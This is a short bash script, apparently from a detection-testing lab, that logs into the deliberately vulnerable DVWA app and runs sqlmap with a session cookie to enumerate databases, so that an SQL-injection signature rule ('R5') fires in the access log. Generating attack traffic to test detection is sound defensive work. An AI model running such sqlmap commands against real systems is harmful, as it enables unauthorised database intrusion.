#!/bin/bash
# Injection SQL sur DVWA -> R5 (signature SQLi dans access.log).
source /scripts/common.sh
dvwa_login
SID=$(dvwa_session)
log "sqlmap sur /vulnerabilities/sqli/ (session ${SID:0:6}...)"
sqlmap -u "$DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=${SID}; security=low" \
  --batch --level=1 --risk=1 --dbs --flush-session --output-dir=/tmp/sqlmap
log "terminé"
